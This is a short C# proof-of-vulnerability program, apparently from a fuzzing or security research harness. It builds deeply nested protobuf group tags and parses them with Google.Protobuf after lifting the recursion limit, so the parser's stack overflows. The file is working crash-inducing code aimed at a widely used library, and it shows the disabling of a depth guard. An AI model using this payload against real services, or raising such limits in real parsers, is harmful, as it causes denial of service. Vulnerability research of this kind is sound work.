// PoV — Google.Protobuf, nested groups with the recursion limit RAISED. Uses the shared NuGet harness
// (ttt/nuget/Ttt.PovRunner): generate g(n), consume, one line per level until the consumer dies or the
// watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the same self-referential
// UnknownFieldSet group recursion as 01-nested-groups. Here the default recursion limit (100) — the
// guard that stops 01 — is lifted via CodedInputStream.CreateWithLimits, so the group recursion runs
// unbounded and the stack actually overflows. Mirrors the mvn 02-raised-limit instance
// (CodedInputStream.setRecursionLimit(Integer.MAX_VALUE)).
using Ttt.PovRunner;
using Google.Protobuf;
using Google.Protobuf.WellKnownTypes;

// `n*200` nested start-group tags (0x0b, field 1 wire type 3) then as many end-group tags (0x0c).
static byte[] Generate(int level)
{
    var n = Math.Max(1, level) * 200;
    var b = new byte[2 * n];
    for (var i = 0; i < n; i++) b[i] = 0x0b;
    for (var i = n; i < 2 * n; i++) b[i] = 0x0c;
    return b;
}

static void Consume(byte[] data)
{
    // Raise both the size and recursion limits so the default depth guard (100) no longer fires; the
    // group recursion then descends once per nested group with no cap.
    using var ms = new MemoryStream(data);
    var cis = CodedInputStream.CreateWithLimits(ms, int.MaxValue, int.MaxValue);
    Empty.Parser.ParseFrom(cis);
}

return BoundedRunner.Run(args, Generate, Consume, "nested-groups-{0}.pb");
